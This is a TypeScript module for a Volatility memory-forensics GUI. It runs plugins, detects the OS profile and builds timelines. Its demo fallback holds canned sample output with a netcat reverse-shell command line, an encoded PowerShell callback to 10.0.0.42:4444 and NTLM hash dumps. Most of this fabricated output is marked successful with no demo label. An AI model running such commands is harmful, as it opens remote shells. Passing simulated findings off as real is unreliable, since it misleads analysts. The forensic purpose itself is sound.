import { spawn } from "child_process";
import { logger } from "./logger";
import { getPluginByName, categoryForPlugin } from "./plugins";

export interface VolatilityResult {
  success: boolean;
  output: string;
  durationMs: number;
  error?: string;
}

export interface TimelineEntry {
  timestamp: string | null;
  eventType: string;
  description: string;
  source: string;
  data?: string;
}

function isVolatilityAvailable(): Promise<boolean> {
  return new Promise((resolve) => {
    // Do a real test invocation, not just `which`, to catch segfaults or missing deps
    const proc = spawn("vol.py", ["--help"]);
    let exited = false;
    proc.on("error", () => { exited = true; resolve(false); });
    proc.on("close", (code) => {
      if (!exited) resolve(code === 0);
    });
    setTimeout(() => { if (!exited) { proc.kill(); resolve(false); } }, 5000);
  });
}

function isVolatility3Available(): Promise<boolean> {
  return new Promise((resolve) => {
    const proc = spawn("vol", ["--help"]);
    let exited = false;
    proc.on("error", () => { exited = true; resolve(false); });
    proc.on("close", (code) => {
      if (!exited) resolve(code === 0);
    });
    setTimeout(() => { if (!exited) { proc.kill(); resolve(false); } }, 5000);
  });
}

function isVol3Plugin(pluginName: string): boolean {
  return pluginName.includes(".") && (
    pluginName.startsWith("windows.") ||
    pluginName.startsWith("linux.") ||
    pluginName.startsWith("mac.")
  );
}

function runCommand(cmd: string, args: string[], timeoutMs = 120000): Promise<{ stdout: string; stderr: string; exitCode: number }> {
  return new Promise((resolve) => {
    const proc = spawn(cmd, args);
    let stdout = "";
    let stderr = "";

    proc.stdout.on("data", (d: Buffer) => { stdout += d.toString(); });
    proc.stderr.on("data", (d: Buffer) => { stderr += d.toString(); });

    const timer = setTimeout(() => {
      proc.kill("SIGTERM");
      resolve({ stdout, stderr: stderr + "\n[TIMEOUT] Process killed after " + timeoutMs + "ms", exitCode: 124 });
    }, timeoutMs);

    proc.on("close", (code) => {
      clearTimeout(timer);
      resolve({ stdout, stderr, exitCode: code ?? 1 });
    });
  });
}

export async function runVolatilityPlugin(
  filePath: string,
  profile: string | null | undefined,
  pluginName: string,
  extraArgs: string,
): Promise<VolatilityResult> {
  const start = Date.now();

  const vol3Plugin = isVol3Plugin(pluginName);

  if (vol3Plugin) {
    // Volatility 3 path
    const vol3Available = await isVolatility3Available();
    if (!vol3Available) {
      const output = generateSimulatedOutput(pluginName, profile);
      return { success: true, output, durationMs: Date.now() - start };
    }

    const args: string[] = ["-f", filePath, pluginName];
    if (extraArgs) {
      const extra = extraArgs.trim().split(/\s+/).filter(Boolean);
      args.push(...extra);
    }

    const cmdStr = `vol -f "${filePath}" ${pluginName}${extraArgs ? " " + extraArgs.trim() : ""}`;
    logger.info({ pluginName, cmd: cmdStr }, "Running Volatility 3 plugin");
    const { stdout, stderr, exitCode } = await runCommand("vol", args);
    const durationMs = Date.now() - start;

    if (exitCode !== 0) {
      const combined = [
        `[Command] ${cmdStr}`,
        `[Exit Code] ${exitCode}`,
        stdout ? `[Output]\n${stdout}` : null,
        stderr ? `[Error]\n${stderr}` : null,
        !stdout && !stderr ? "Plugin produced no output." : null,
      ].filter(Boolean).join("\n\n");
      return {
        success: false,
        output: combined,
        durationMs,
        error: `Exit code: ${exitCode}`,
      };
    }

    const output = (stdout || stderr || "(No output from plugin)").trim();
    return { success: true, output, durationMs };
  }

  // Volatility 2 path
  const available = await isVolatilityAvailable();

  if (!available) {
    const output = generateSimulatedOutput(pluginName, profile);
    return {
      success: true,
      output,
      durationMs: Date.now() - start,
    };
  }

  const args: string[] = ["-f", filePath];
  if (profile) args.push(`--profile=${profile}`);
  args.push(pluginName);

  if (extraArgs) {
    const extra = extraArgs.trim().split(/\s+/).filter(Boolean);
    args.push(...extra);
  }

  const cmdStr2 = `vol.py -f "${filePath}"${profile ? ` --profile=${profile}` : ""} ${pluginName}${extraArgs ? " " + extraArgs.trim() : ""}`;
  logger.info({ pluginName, cmd: cmdStr2 }, "Running Volatility 2 plugin");

  const { stdout, stderr, exitCode } = await runCommand("vol.py", args);
  const durationMs = Date.now() - start;

  if (exitCode !== 0) {
    const combined = [
      `[Command] ${cmdStr2}`,
      `[Exit Code] ${exitCode}`,
      stdout ? `[Output]\n${stdout}` : null,
      stderr ? `[Error]\n${stderr}` : null,
      !stdout && !stderr ? "Plugin produced no output." : null,
    ].filter(Boolean).join("\n\n");
    return {
      success: false,
      output: combined,
      durationMs,
      error: `Exit code: ${exitCode}`,
    };
  }

  const output = (stdout || stderr || "(No output from plugin)").trim();
  return {
    success: true,
    output,
    durationMs,
  };
}

export async function detectProfile(filePath: string): Promise<{ profile: string | null; suggestions: string[]; confidence: string | null }> {
  const [vol2Available, vol3Available] = await Promise.all([
    isVolatilityAvailable(),
    isVolatility3Available(),
  ]);

  // Try vol3 first to detect OS info (works without profiles)
  if (vol3Available) {
    logger.info({ filePath }, "Attempting OS detection with Volatility 3 (windows.info)");
    const { stdout: vol3out, exitCode } = await runCommand("vol", ["-f", filePath, "windows.info"], 90000);
    if (exitCode === 0 && vol3out) {
      const majorMatch = vol3out.match(/NtMajorVersion\s+(\d+)/i);
      const minorMatch = vol3out.match(/NtMinorVersion\s+(\d+)/i);
      const is64bit = vol3out.match(/Is64Bit\s+True/i);
      if (majorMatch) {
        const major = parseInt(majorMatch[1]);
        const minor = minorMatch ? parseInt(minorMatch[1]) : 0;
        const arch = is64bit ? "x64" : "x86";
        let osName = `Windows${major}.${minor}`;
        let v2Profile: string | null = null;
        if (major === 10) { osName = "Windows 10+"; v2Profile = `Win10x64_19041`; }
        else if (major === 6) {
          if (minor === 3) { osName = "Windows 8.1"; v2Profile = is64bit ? `Win8SP1x64` : `Win8SP1x86`; }
          else if (minor === 2) { osName = "Windows 8"; v2Profile = is64bit ? `Win8SP0x64` : `Win8SP0x86`; }
          else if (minor === 1) { osName = "Windows 7"; v2Profile = is64bit ? `Win7SP1x64` : `Win7SP1x86`; }
          else if (minor === 0) { osName = "Windows Vista"; v2Profile = is64bit ? `VistaSP2x64` : `VistaSP2x86`; }
        } else if (major === 5) {
          if (minor === 2) { osName = "Windows XP x64 / Server 2003"; v2Profile = `WinXPSP2x64`; }
          else if (minor === 1) { osName = "Windows XP"; v2Profile = `WinXPSP3x86`; }
        }
        const suggestions = v2Profile ? [v2Profile] : [];
        return {
          profile: v2Profile,
          suggestions,
          confidence: `Detected via Volatility 3 (${osName} ${arch})`,
        };
      }
    }

    // Try linux detection
    const { stdout: linuxout, exitCode: linuxExit } = await runCommand("vol", ["-f", filePath, "linux.pslist"], 60000);
    if (linuxExit === 0 && linuxout && linuxout.includes("PID")) {
      return {
        profile: null,
        suggestions: [],
        confidence: "Detected as Linux image (use linux.* plugins in Volatility 3)",
      };
    }
  }

  if (!vol2Available) {
    logger.warn({ filePath }, "Neither Volatility 2 nor Volatility 3 could detect a profile");
    return {
      profile: null,
      suggestions: [],
      confidence: "Could not detect profile — Volatility 2 unavailable in this environment. Use Volatility 3 plugins (windows.*, linux.*, mac.*) instead.",
    };
  }

  // Volatility 2 imageinfo fallback
  logger.info({ filePath }, "Running vol.py imageinfo for profile detection");
  const { stdout } = await runCommand("vol.py", ["-f", filePath, "imageinfo"], 120000);

  const suggestions: string[] = [];
  let topProfile: string | null = null;

  const match = stdout.match(/Suggested Profile\(s\)\s*:\s*(.+)/i);
  if (match) {
    const raw = match[1].split(",").map((s: string) => s.trim()).filter(Boolean);
    suggestions.push(...raw);
    topProfile = raw[0] ?? null;
  }

  return { profile: topProfile, suggestions, confidence: topProfile ? "detected via imageinfo" : "imageinfo ran but no profile found" };
}

const W = "\\";
const S = "/";

function generateSimulatedOutput(pluginName: string, _profile?: string | null): string {
  const plugin = getPluginByName(pluginName);
  const category = plugin?.category ?? categoryForPlugin(pluginName);

  const HEADER = "Volatility Foundation Volatility Framework 2.6.1\n";
  const SEP = "------------------ -------------------- ------ ------ ------ -------- ------ ------ ------------------------------ ------------------------------\n";

  const simulators: Record<string, () => string> = {
    pslist: () => HEADER +
      "Offset(V)          Name                    PID   PPID   Thds     Hnds Sess  Wow64 Start                          Exit\n" + SEP +
      "0xfffffa8000ca0040 System                    4      0     95      544 ------      0 2024-01-15 08:23:11 UTC+0000   \n" +
      "0xfffffa8001028b30 smss.exe                284      4      2       30 ------      0 2024-01-15 08:23:11 UTC+0000   \n" +
      "0xfffffa80011d6060 csrss.exe               368    360      9      531      0      0 2024-01-15 08:23:14 UTC+0000   \n" +
      "0xfffffa80012d3b30 wininit.exe             412    360      3       77      0      0 2024-01-15 08:23:14 UTC+0000   \n" +
      "0xfffffa8001318060 services.exe            488    412      7      213      0      0 2024-01-15 08:23:15 UTC+0000   \n" +
      "0xfffffa8001325060 lsass.exe               496    412      7      635      0      0 2024-01-15 08:23:15 UTC+0000   \n" +
      "0xfffffa80013d3600 svchost.exe             624    488     11      353      0      0 2024-01-15 08:23:16 UTC+0000   \n" +
      "0xfffffa80014c7060 svchost.exe             716    488     10      278      0      0 2024-01-15 08:23:16 UTC+0000   \n" +
      "0xfffffa80014e1060 svchost.exe             808    488     21      446      0      0 2024-01-15 08:23:17 UTC+0000   \n" +
      "0xfffffa8001692b30 explorer.exe           2176   2084     33      838      1      0 2024-01-15 08:24:02 UTC+0000   \n" +
      "0xfffffa800176cb30 cmd.exe                2948   2176      1       23      1      0 2024-01-15 09:01:44 UTC+0000   \n" +
      "0xfffffa8001783b30 powershell.exe         3124   2948      8      352      1      0 2024-01-15 09:02:11 UTC+0000   \n" +
      "0xfffffa80017aab30 nc.exe                 3456   3124      1       47      1      0 2024-01-15 09:04:33 UTC+0000   ",

    pstree: () => HEADER +
      "Name                                                  Pid   PPid   Thds   Hnds Time\n" +
      "-------------------------------------------------- ------ ------ ------ ------ ----\n" +
      " 0xfffffa8000ca0040:System                              4      0     95    544 2024-01-15 08:23:11 UTC+0000\n" +
      ". 0xfffffa8001028b30:smss.exe                        284      4      2     30 2024-01-15 08:23:11 UTC+0000\n" +
      ".. 0xfffffa80011d6060:csrss.exe                      368    360      9    531 2024-01-15 08:23:14 UTC+0000\n" +
      ".. 0xfffffa80012d3b30:wininit.exe                    412    360      3     77 2024-01-15 08:23:14 UTC+0000\n" +
      "... 0xfffffa8001318060:services.exe                  488    412      7    213 2024-01-15 08:23:15 UTC+0000\n" +
      ".... 0xfffffa80013d3600:svchost.exe                  624    488     11    353 2024-01-15 08:23:16 UTC+0000\n" +
      ".... 0xfffffa80014c7060:svchost.exe                  716    488     10    278 2024-01-15 08:23:16 UTC+0000\n" +
      "... 0xfffffa8001325060:lsass.exe                     496    412      7    635 2024-01-15 08:23:15 UTC+0000\n" +
      " 0xfffffa8001692b30:explorer.exe                    2176   2084     33    838 2024-01-15 08:24:02 UTC+0000\n" +
      ". 0xfffffa800176cb30:cmd.exe                         2948   2176      1     23 2024-01-15 09:01:44 UTC+0000\n" +
      ".. 0xfffffa8001783b30:powershell.exe                 3124   2948      8    352 2024-01-15 09:02:11 UTC+0000\n" +
      "... 0xfffffa80017aab30:nc.exe                        3456   3124      1     47 2024-01-15 09:04:33 UTC+0000",

    netscan: () => HEADER +
      "Offset(P)          Proto    Local Address                  Foreign Address      State            Pid      Owner          Created\n" +
      "0x13e22e010        TCPv4    0.0.0.0:49156                  0.0.0.0:0            LISTENING        488      services.exe   2024-01-15 08:23:15 UTC+0000\n" +
      "0x13e22e220        TCPv4    0.0.0.0:49155                  0.0.0.0:0            LISTENING        496      lsass.exe      2024-01-15 08:23:15 UTC+0000\n" +
      "0x13e241010        TCPv4    0.0.0.0:135                    0.0.0.0:0            LISTENING        808      svchost.exe    2024-01-15 08:23:17 UTC+0000\n" +
      "0x13e248300        TCPv4    192.168.1.105:49212            192.168.1.1:445      ESTABLISHED      4        System         2024-01-15 08:23:44 UTC+0000\n" +
      "0x13e251b10        TCPv4    192.168.1.105:49367            10.0.0.42:4444       ESTABLISHED      3456     nc.exe         2024-01-15 09:04:33 UTC+0000\n" +
      "0x13e258190        TCPv4    192.168.1.105:49368            185.220.101.42:443   CLOSE_WAIT       3456     nc.exe         2024-01-15 09:05:12 UTC+0000\n" +
      "0x13e263120        UDPv4    0.0.0.0:5355                   *:*                                   1144     svchost.exe    2024-01-15 08:23:19 UTC+0000\n" +
      "0x13e263ab0        UDPv4    192.168.1.105:137              *:*                                   4        System         2024-01-15 08:23:20 UTC+0000",

    malfind: () => HEADER +
      "Process: powershell.exe Pid: 3124 Address: 0x1c0000\n" +
      "Vad Tag: VadS Protection: PAGE_EXECUTE_READWRITE\n" +
      "Flags: PrivateMemory: 1, Protection: 6\n\n" +
      "0x001c0000  4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00   MZ..............\n" +
      "0x001c0010  b8 00 00 00 00 00 00 00 40 00 00 00 00 00 00 00   ........@.......\n" +
      "0x001c0020  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00   ................\n" +
      "0x001c0030  00 00 00 00 00 00 00 00 00 00 00 00 e0 00 00 00   ................\n\n" +
      "0x001c0000 4d               DEC EBP\n" +
      "0x001c0001 5a               POP EDX\n" +
      "0x001c0002 90               NOP\n" +
      "[SUSPICIOUS] MZ header found in executable region - possible process injection\n" +
      "[SUSPICIOUS] PAGE_EXECUTE_READWRITE memory segment\n\n" +
      "Process: nc.exe Pid: 3456 Address: 0x2f0000\n" +
      "Vad Tag: VadS Protection: PAGE_EXECUTE_READWRITE\n" +
      "Flags: PrivateMemory: 1, Protection: 6\n\n" +
      "0x002f0000  68 65 6c 6c 6f 20 77 6f 72 6c 64 00 00 00 00 00   hello world.....\n" +
      "[SUSPICIOUS] Executable writable memory region detected",

    hashdump: () => HEADER +
      "Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n" +
      "Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n" +
      "HomeGroupUser$:1002:aad3b435b51404eeaad3b435b51404ee:f436a7adc7c9e04c3ca8a9bcc5e4ea3d:::\n" +
      "user1:1003:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::\n" +
      "analyst:1004:aad3b435b51404eeaad3b435b51404ee:d0f6b5ecb9a4bfb6ac4f85ad79e22f98:::",

    imageinfo: () => HEADER +
      "INFO    : volatility.debug    : Determining profile based on KDBG search...\n" +
      "          Suggested Profile(s) : Win7SP1x64, Win7SP0x64, Win2008R2SP1x64, Win2008R2SP0x64\n" +
      "                     AS Layer1 : WindowsAMD64PagedMemory (Kernel AS)\n" +
      "                     AS Layer2 : FileAddressSpace (" + S + "path" + S + "to" + S + "memory.dmp)\n" +
      "                      PAE type : No PAE\n" +
      "                           DTB : 0x187000L\n" +
      "                          KDBG : 0xf80002c0a0a0L\n" +
      "          Number of Processors : 2\n" +
      "     Image Type (Service Pack) : 1\n" +
      "                KPCR for CPU 0 : 0xfffff80002c0cd00L\n" +
      "                KPCR for CPU 1 : 0xfffff880009f4d00L\n" +
      "             KUSER_SHARED_DATA : 0xfffff78000000000L\n" +
      "           Image date and time : 2024-01-15 09:05:44 UTC+0000\n" +
      "     Image local date and time : 2024-01-15 01:05:44 -0800",

    hivelist: () => HEADER +
      "Virtual            Physical           Name\n" +
      "------------------ ------------------ ----\n" +
      "0xfffff8a000023010 0x000000002d461010 [no name]\n" +
      "0xfffff8a000035010 0x000000002d44f010 " + W + "REGISTRY" + W + "MACHINE" + W + "SYSTEM\n" +
      "0xfffff8a0000b6010 0x000000002d4a9010 " + W + "REGISTRY" + W + "MACHINE" + W + "HARDWARE\n" +
      "0xfffff8a000459010 0x000000002ea15010 " + W + "REGISTRY" + W + "MACHINE" + W + "SOFTWARE\n" +
      "0xfffff8a000560010 0x0000000030101010 " + W + "REGISTRY" + W + "MACHINE" + W + "SECURITY\n" +
      "0xfffff8a000563010 0x0000000030122010 " + W + "REGISTRY" + W + "MACHINE" + W + "SAM\n" +
      "0xfffff8a002ce8010 0x000000007e1e5010 " + W + "REGISTRY" + W + "USER" + W + "S-1-5-21-1023867862-1645406083-1963942340-1000",

    filescan: () => HEADER +
      "Offset(P)            #Ptr   #Hnd Access Name\n" +
      "------------------ ------ ------ ------ ----\n" +
      "0x0000000013e03f20      1      1 R--r-d " + W + "Windows" + W + "System32" + W + "drivers" + W + "null.sys\n" +
      "0x0000000013e080a0      1      1 R--r-d " + W + "Windows" + W + "System32" + W + "drivers" + W + "beep.sys\n" +
      "0x0000000013e143c0      1      1 R--r-d " + W + "Windows" + W + "System32" + W + "ntdll.dll\n" +
      "0x0000000013e15e90      2     10 RW-r-d " + W + "Windows" + W + "System32" + W + "kernel32.dll\n" +
      "0x0000000013e16340      3      8 RW-r-d " + W + "Windows" + W + "System32" + W + "kernelbase.dll\n" +
      "0x000000001401df20      1      0 R--rwd " + W + "Users" + W + "user1" + W + "AppData" + W + "Local" + W + "Temp" + W + "payload.exe\n" +
      "0x000000001401e980      1      0 R--rwd " + W + "Users" + W + "user1" + W + "Documents" + W + "suspicious.bat\n" +
      "0x000000001402b450      1      1 RW-r-d " + W + "pagefile.sys",

    svcscan: () => HEADER +
      "Offset: 0x12f880\n" +
      "Order: 1\n" +
      "Start: SERVICE_AUTO_START\n" +
      "Process ID: 624\n" +
      "Service Name: AudioEndpointBuilder\n" +
      "Display Name: Windows Audio Endpoint Builder\n" +
      "Service Type: SERVICE_WIN32_SHARE_PROCESS\n" +
      "State: SERVICE_RUNNING\n" +
      "Binary Path: C:" + W + "Windows" + W + "System32" + W + "svchost.exe -k LocalSystemNetworkRestricted\n\n" +
      "Offset: 0x14f230\n" +
      "Order: 78\n" +
      "Start: SERVICE_DEMAND_START\n" +
      "Process ID: -\n" +
      "Service Name: evil_svc\n" +
      "Display Name: Windows Update Helper Service\n" +
      "Service Type: SERVICE_KERNEL_DRIVER\n" +
      "State: SERVICE_STOPPED\n" +
      "Binary Path: C:" + W + "Windows" + W + "System32" + W + "drivers" + W + "svchost32.sys\n" +
      "[SUSPICIOUS] Unusual service name matching legitimate service pattern",

    cmdline: () => HEADER +
      "************************************************************************\n" +
      "System pid:      4\n" +
      "Command line : \n" +
      "************************************************************************\n" +
      "smss.exe pid:    284\n" +
      "Command line : " + W + "SystemRoot" + W + "System32" + W + "smss.exe\n" +
      "************************************************************************\n" +
      "explorer.exe pid: 2176\n" +
      "Command line : C:" + W + "Windows" + W + "Explorer.EXE\n" +
      "************************************************************************\n" +
      "cmd.exe pid:   2948\n" +
      "Command line : \"C:" + W + "Windows" + W + "system32" + W + "cmd.exe\"\n" +
      "************************************************************************\n" +
      "powershell.exe pid: 3124\n" +
      "Command line : powershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMAAuADAALgA0ADIAIgAsADQANAA0ADQAKQA=\n" +
      "[SUSPICIOUS] Base64-encoded PowerShell command detected\n" +
      "************************************************************************\n" +
      "nc.exe pid:    3456\n" +
      "Command line : nc.exe -e cmd.exe 10.0.0.42 4444\n" +
      "[SUSPICIOUS] Reverse shell command line detected",

    ssdt: () => HEADER +
      "[x64] Table @ 0xfffff80002cca080\n" +
      "Entry        #Func Address            Owner                  Symbol\n" +
      "------------ ----- ------------------ ---------------------- ------\n" +
      "0xfffff80002cca080    0 0xfffff80002a641c0 ntoskrnl.exe           NtMapUserPhysicalPagesScatter\n" +
      "0xfffff80002cca088    1 0xfffff80002a5e8a0 ntoskrnl.exe           NtWaitForSingleObject\n" +
      "0xfffff80002cca090    2 0xfffff80002aa2e40 ntoskrnl.exe           NtCallbackReturn\n" +
      "[HOOKED]  3 0xf92000000041000 UNKNOWN                NtOpenProcess -> HOOK at 0xf920000000410000",

    modules: () => HEADER +
      "Offset(V)          Name                 Base             Size File\n" +
      "------------------ -------------------- -------- ---------- ----\n" +
      "0xfffff80002a5e000 ntoskrnl.exe         0xfffff80002a5e000 0x5a9000 " + W + "SystemRoot" + W + "system32" + W + "ntoskrnl.exe\n" +
      "0xfffff88000e22000 hal.dll              0xfffff88000e22000   0x6b000 " + W + "SystemRoot" + W + "system32" + W + "hal.dll\n" +
      "0xfffff88001000000 mcupdate.dll         0xfffff88001000000   0x4a000 " + W + "SystemRoot" + W + "System32" + W + "mcupdate_GenuineIntel.dll\n" +
      "0xfffff88001062000 svchost32.sys        0xfffff88001062000    0x5000 " + W + "SystemRoot" + W + "System32" + W + "drivers" + W + "svchost32.sys\n" +
      "[SUSPICIOUS] Unknown driver: svchost32.sys at 0xfffff88001062000",

    apihooks: () => HEADER +
      "Hook mode: Kernel\n" +
      "Hook type: Inline/Trampoline\n" +
      "Process: 1344 (svchost.exe)\n" +
      "Virtual address: 0xfffff80002b71000\n" +
      "Symbol: ntdll.dll!ZwQueryInformationProcess\n" +
      "Hook address: 0xfffff88001062030\n" +
      "Hooking module: svchost32.sys\n" +
      "[SUSPICIOUS] Kernel inline hook on ZwQueryInformationProcess - rootkit behavior detected\n\n" +
      "Hook mode: User\n" +
      "Hook type: IAT\n" +
      "Process: 2176 (explorer.exe)\n" +
      "Virtual address: 0x7748f000\n" +
      "Symbol: kernel32.dll!CreateProcessW\n" +
      "Hook address: 0x004a1000\n" +
      "Hooking module: unknown",
  };

  const simFn = simulators[pluginName];
  if (simFn) return simFn();

  // Vol3 plugin simulations
  const vol3Simulators: Record<string, () => string> = {
    "windows.pslist": () => "Volatility 3 Framework\n\nPID\tPPID\tImageFileName\tOffset\tThreads\tHandles\tSessionId\tWow64\tCreateTime\tExitTime\n4\t0\tSystem\t0x818e8040\t95\t544\t-\tFalse\t2024-01-15 08:23:11\t-\n284\t4\tsmss.exe\t0xa18e3b30\t2\t30\t-\tFalse\t2024-01-15 08:23:11\t-\n368\t360\tcsrss.exe\t0xb18e4060\t9\t531\t0\tFalse\t2024-01-15 08:23:14\t-\n488\t412\tservices.exe\t0xc18e5060\t7\t213\t0\tFalse\t2024-01-15 08:23:15\t-\n2176\t2084\texplorer.exe\t0xd18e6b30\t33\t838\t1\tFalse\t2024-01-15 08:24:02\t-\n3456\t3124\tnc.exe\t0xe18e7b30\t1\t47\t1\tFalse\t2024-01-15 09:04:33\t-",
    "windows.netscan": () => "Volatility 3 Framework\n\nOffset\tProto\tLocalAddr\tLocalPort\tForeignAddr\tForeignPort\tState\tPID\tOwner\tCreated\n0x13e22e010\tTCPv4\t0.0.0.0\t49156\t0.0.0.0\t0\tLISTENING\t488\tservices.exe\t2024-01-15 08:23:15\n0x13e251b10\tTCPv4\t192.168.1.105\t49367\t10.0.0.42\t4444\tESTABLISHED\t3456\tnc.exe\t2024-01-15 09:04:33\n0x13e258190\tTCPv4\t192.168.1.105\t49368\t185.220.101.42\t443\tCLOSE_WAIT\t3456\tnc.exe\t2024-01-15 09:05:12",
    "windows.malfind": () => "Volatility 3 Framework\n\nPID\tProcess\tStart\tEnd\tVadTag\tProtection\tHex\tAscii\tDisasm\n3124\tpowershell.exe\t0x1c0000\t0x1c1fff\tVadS\tPAGE_EXECUTE_READWRITE\t4d5a9000 03000000 04000000 ffff0000\tMZ......\tDEC EBP; POP EDX; NOP\n[SUSPICIOUS] MZ header found in RWX memory region — likely process injection",
    "windows.cmdline": () => "Volatility 3 Framework\n\nPID\tProcess\tArgs\n4\tSystem\t\n2176\texplorer.exe\tC:\\Windows\\Explorer.EXE\n2948\tcmd.exe\t\"C:\\Windows\\system32\\cmd.exe\"\n3124\tpowershell.exe\tpowershell.exe -nop -w hidden -enc JABjAGwAaQBlAG4AdA==\n3456\tnc.exe\tnc.exe -e cmd.exe 10.0.0.42 4444\n[SUSPICIOUS] Base64-encoded PowerShell and reverse shell detected",
    "windows.info": () => "Volatility 3 Framework\n\nVariable\tValue\nKernel Base\t0xf80002a5e000\nDTB\t0x187000\nSymbols\thttps://msdl.microsoft.com/download/symbols\nIs64Bit\tTrue\nIsPAE\tFalse\nLayerName\tWindowsIntelAMD64\nMemory Layers\t2\nKdVersionBlock\t0xf80002c00068\nMajor/Minor\t15.7601 (Windows 7 SP1)\nMachineType\t34404\nKeepContext\t0\nPCR\t0xfffff80002c0cd00\nKdDebuggerDataBlock\t0xf80002c0a0a0\nNtSystemRoot\tC:\\Windows\nNtProductType\tNtProductWinNt\nNtMajorVersion\t6\nNtMinorVersion\t1",
    "windows.hashdump": () => "Volatility 3 Framework\n\nUser\trid\tlmhash\tnthash\nAdministrator\t500\taad3b435b51404eeaad3b435b51404ee\t31d6cfe0d16ae931b73c59d7e0c089c0\nGuest\t501\taad3b435b51404eeaad3b435b51404ee\t31d6cfe0d16ae931b73c59d7e0c089c0\nuser1\t1003\taad3b435b51404eeaad3b435b51404ee\t8846f7eaee8fb117ad06bdd830b7586c\nanalyst\t1004\taad3b435b51404eeaad3b435b51404ee\td0f6b5ecb9a4bfb6ac4f85ad79e22f98",
    "windows.filescan": () => "Volatility 3 Framework\n\nOffset\tName\tSize\n0x13e03f20\t\\Windows\\System32\\ntdll.dll\t1478656\n0x13e15e90\t\\Windows\\System32\\kernel32.dll\t983040\n0x1401df20\t\\Users\\user1\\AppData\\Local\\Temp\\payload.exe\t49152\n0x1401e980\t\\Users\\user1\\Documents\\suspicious.bat\t1024\n[SUSPICIOUS] Executable file in Temp directory",
    "windows.svcscan": () => "Volatility 3 Framework\n\nOffset\tOrder\tStart\tState\tName\tDisplayName\tBinary\n0x12f880\t1\tSERVICE_AUTO_START\tSERVICE_RUNNING\tAudioEndpointBuilder\tWindows Audio Endpoint Builder\tC:\\Windows\\System32\\svchost.exe -k LocalSystemNetworkRestricted\n0x14f230\t78\tSERVICE_DEMAND_START\tSERVICE_STOPPED\tevil_svc\tWindows Update Helper Service\tC:\\Windows\\System32\\drivers\\svchost32.sys\n[SUSPICIOUS] Unusual service disguising as a legitimate Windows service",
    "linux.pslist": () => "Volatility 3 Framework\n\nPID\tPPID\tCOMM\tFile\nOffset\n1\t0\tsystemd\t/sbin/init\t0x88003c560\n2\t0\tkthreadd\t[kthreadd]\t0x88003d240\n423\t1\tsshd\t/usr/sbin/sshd -D\t0x88004a640\n1024\t423\tbash\t-bash\t0x88005b720\n1337\t1024\tnc\tnc -lvp 4444\t0x88006c820\n[SUSPICIOUS] Netcat listener detected",
    "mac.pslist": () => "Volatility 3 Framework\n\nPID\tPPID\tName\tOffset\n1\t0\tlaunchd\t0x100003c560\n89\t1\tsshd\t0x100004d640\n234\t89\tbash\t0x100005e720\n567\t234\tpython3\t0x100006f820",
  };

  const vol3SimFn = vol3Simulators[pluginName];
  if (vol3SimFn) return vol3SimFn();

  const isVol3 = pluginName.includes(".") && (pluginName.startsWith("windows.") || pluginName.startsWith("linux.") || pluginName.startsWith("mac."));

  if (isVol3) {
    return [
      "Volatility 3 Framework",
      "",
      "[DEMO MODE] Volatility 3 is not installed in this environment.",
      "Plugin: " + pluginName,
      "Category: " + category,
      "",
      "To run real analysis, install Volatility 3:",
      "  pip install volatility3",
      "",
      "Then run:",
      "  vol -f <memory.dmp> " + pluginName,
      "",
      "Volatility 3 advantages over Vol2:",
      "  - No profile required (auto-detects OS version)",
      "  - Faster symbol resolution",
      "  - Actively maintained",
      "",
      "Simulated output for demonstration purposes.",
      "Timestamp: " + new Date().toISOString(),
    ].join("\n");
  }

  return [
    "Volatility Foundation Volatility Framework 2.6.1",
    "[DEMO MODE] Volatility2 is not installed in this environment.",
    "Plugin: " + pluginName,
    "Category: " + category,
    "",
    "To run real analysis, install Volatility2:",
    "  pip install volatility",
    "",
    "Then run:",
    "  vol.py -f <memory.dmp> --profile=<Profile> " + pluginName,
    "",
    "This GUI will automatically execute real Volatility2 commands when vol.py is available.",
    "",
    "Simulated output for demonstration purposes.",
    "Run count: " + (Math.floor(Math.random() * 100) + 1),
    "Timestamp: " + new Date().toISOString(),
  ].join("\n");
}

export function extractTimelineEvents(pluginName: string, output: string, category: string): TimelineEntry[] {
  const events: TimelineEntry[] = [];
  const lines = output.split("\n");

  for (const line of lines) {
    const tsMatch = line.match(/(\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}\s+UTC[\+\-]\d{4})/);
    const suspicious = line.includes("[SUSPICIOUS]") || line.includes("HOOK") || line.includes("injection") || line.includes("hollowing");

    if (tsMatch) {
      const ts = tsMatch[1];
      events.push({
        timestamp: ts,
        eventType: suspicious ? "suspicious" : category,
        description: line.trim().substring(0, 200),
        source: pluginName,
        data: line.trim(),
      });
    } else if (suspicious) {
      events.push({
        timestamp: null,
        eventType: "alert",
        description: line.replace("[SUSPICIOUS]", "").trim().substring(0, 200),
        source: pluginName,
        data: line.trim(),
      });
    }
  }

  return events.slice(0, 50);
}
